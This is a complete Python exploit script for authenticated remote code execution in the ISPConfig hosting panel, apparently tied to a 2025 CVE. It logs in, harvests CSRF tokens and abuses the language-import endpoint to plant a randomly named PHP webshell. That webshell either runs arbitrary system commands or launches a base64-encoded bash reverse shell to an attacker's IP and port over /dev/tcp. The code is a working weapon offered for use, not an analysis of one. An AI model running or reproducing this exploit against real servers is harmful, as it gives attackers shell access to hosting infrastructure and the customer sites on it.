import requests
from bs4 import BeautifulSoup
import urllib3
import random
import string
import secrets
import argparse
import re
import base64
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def build_payload(file_name: str, version: str, command=None, reverse_shell=None) -> str:

    if command:
        payload = f"<?php system(\"{command}\"); ?>"
    elif reverse_shell:
        ip, port = reverse_shell.split(":")
        shell = f"/bin/bash -i >& /dev/tcp/{ip}/{port} 0>&1"
        b64_shell = base64.b64encode(shell.encode()).decode()
        payload = f'<?php system("echo {b64_shell} | base64 -d | bash"); ?>'
    else:
        payload = "<?php phpinfo(); ?>"

    payload_content = f"""---|ISPConfig Language File|{version}|ll
--|dashboard|ll|ll.lng
<?php

?>

--|dashboard|ll|{file_name}
$wb['available_modules_txt'] = '{payload}';

--|dashboard|ll|ll.lng
<?php

?>

PHP_EOL;
---|EOF""".encode()

    return payload_content



def generate_random_string():
        characters = string.ascii_letters
        return ''.join(secrets.choice(characters) for _ in range(7))

class Exploit:
    def __init__(self, target: str, username: str, password: str):
        self.target = target.rstrip('/')
        self.username = username
        self.password = password
        self.session = requests.Session()

    def login(self) -> bool:
        login_url = f"{self.target}/login/index.php"
        login_data = {
            "username": self.username,
            "password": self.password,
            "s_mod":"login",
            "s_pg":"index"
        }

        response = self.session.post(login_url, data=login_data, verify=False, allow_redirects=False)

        if response.status_code == 302:
            print("[+] Login successful")
            print("[i] Cookies after login:", self.session.cookies.get_dict())
            return True
        else:
            print(f"[-] Login failed")
            return False

    def get_csrf_tokens(self, import_path: str) -> dict:
        """
        Fetch CSRF tokens from the same page where POST will be submitted
        """
        url = f"{self.target}{import_path}"
        response = self.session.get(url, verify=False)
        if response.status_code != 200:
            print(f"[-] Failed to load POST page. Status: {response.status_code}")
            return {}

        soup = BeautifulSoup(response.text, 'html.parser')
        tokens = {}

        for tag in soup.find_all('input', type='hidden'):
            name = tag.get('name')
            value = tag.get('value')
            if name and value:
                tokens[name] = value

        print(f"[+] Extracted CSRF tokens: {tokens}")
        return tokens

    def get_version(self) -> str:
        """
        Fetches ISPConfig version from /help/version.php
        """
        version_url = f"{self.target}/help/version.php"
        try:
            response = self.session.get(version_url, verify=False)
            if response.status_code != 200:
                print(f"[-] Failed to fetch version. Status: {response.status_code}")
                return ""
            
            soup = BeautifulSoup(response.text, "html.parser")
            version_tag = soup.find("p", class_="frmTextHead")

            if version_tag:
                match = re.search(r"ISPConfig Version:\s*([^\s<]+)", version_tag.text)
                if match:
                    version = match.group(1).strip()
                    print(f"[+] Detected ISPConfig Version: {version}")
                    return version
                else:
                    print("[-] Version pattern not found in text.")
                    return ""
            else:
                print("[-] Version tag not found in HTML.")
                return ""

        except Exception as e:
            print(f"[-] Error while fetching version: {e}")
            return ""

    def send_exploit(self, import_path: str, csrf_tokens: dict, version: str, command=None, reverse_shell=None, ):

        csrf_id = csrf_tokens.get("_csrf_id", "")
        csrf_key = csrf_tokens.get("_csrf_key", "")

        rnd = generate_random_string()
        file_name = str(rnd) + ".php"

        payload_content = build_payload(file_name, version, command=command, reverse_shell=reverse_shell)

        boundary = "----geckoformboundary" + ''.join(random.choices(string.hexdigits, k=32))
        headers = {
            "Content-Type": f"multipart/form-data; boundary={boundary}",
            "Connection": "close",
            "User-Agent": "Mozilla/5.0",
            "Origin": f"{self.target}",
            "Referer": f"{self.target}/index.php",
        }

        body = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="file"; filename="hack"\r\n'
            f"Content-Type: application/octet-stream\r\n\r\n"
        ).encode() + payload_content + (
            f"\r\n--{boundary}\r\n"
            f'Content-Disposition: form-data; name="_csrf_id"\r\n\r\n'
            f"{csrf_id}\r\n"
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="_csrf_key"\r\n\r\n'
            f"{csrf_key}\r\n"
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="id"\r\n\r\n'
            f"\r\n"
            f"--{boundary}--\r\n"
        ).encode()

        hack_path = "/dashboard/lib/lang/" + file_name

        url = f"{self.target}{import_path}"
        response = self.session.post(url, headers=headers, data=body, verify=False)
        if response.status_code == 200 and file_name in response.text:
            print("[+] Exploit successful! [+]")
            print(f"{self.target}{hack_path}")
        else:
            print("[-] Exploit failed [-]")

def parse_args():
    parser = argparse.ArgumentParser(
        description="CVE-2025-..."
    )

    parser.add_argument("-u", "--url", required=True, help="Target base URL (e.g. https://example.com)")
    parser.add_argument("-username", required=True, help="Username for login")
    parser.add_argument("-password", required=True, help="Password for login")
    parser.add_argument("-c", "--command", required=False, help="Execute a single command on the target")
    parser.add_argument("-shell", required=False, help="Reverse shell listener (format: attacker_ip:port)")

    return parser.parse_args()

def main():
    args = parse_args()

    target = args.url.strip()
    username = args.username.strip()
    password = args.password.strip()

    import_path = "/admin/language_import.php"

    client = Exploit(target, username, password)

    if not client.login():
        return

    # Get CSRF tokens from the post page itself
    csrf_tokens = client.get_csrf_tokens(import_path)
    
    version = client.get_version()
    if version == "":
        version = "3.3.0p2"

    # Send exploit
    client.send_exploit(import_path, csrf_tokens, version, command=args.command, reverse_shell=args.shell)
    

if __name__ == "__main__":
    main()
